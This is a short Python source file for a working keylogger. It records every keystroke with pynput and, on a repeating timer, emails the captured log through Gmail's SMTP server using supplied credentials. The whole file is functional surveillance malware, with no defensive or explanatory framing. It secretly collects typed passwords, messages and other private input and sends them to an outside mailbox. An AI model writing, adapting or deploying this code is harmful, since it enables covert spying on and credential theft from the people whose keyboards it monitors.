import pynput.keyboard,threading,smtplib

class Keylogger:
    def __init__(self, time_interval, email, password):
        self.log = "Keylogger_Started"
        self.interval = time_interval
        self.email = email
        self.password = password

    def append_to_log(self,string):
        self.log += string

    def process_key_press(self ,key):
        if isinstance(key, pynput.keyboard.KeyCode):
            try:
                current_key = key.char
            except AttributeError:
                current_key = " "
        else:
            current_key = " "+str(key)+" "
        self.append_to_log(current_key)

    def send_mail(self,email, password, message):
        server = smtplib.SMTP("smtp.gmail.com", 587)
        server.starttls()
        server.login(email, password)
        server.sendmail(email, email, message)
        server.quit()

    def report(self):
        print(self.log)
        self.send_mail(self.email,self.password, "\n\n"+self.log)
        self.log = ""
        timer = threading.Timer(self.interval, self.report)
        timer.start()

    def start(self):
        keyboard_listener = pynput.keyboard.Listener(on_press=self.process_key_press)
        with keyboard_listener:
            self.report()
            keyboard_listener.join()

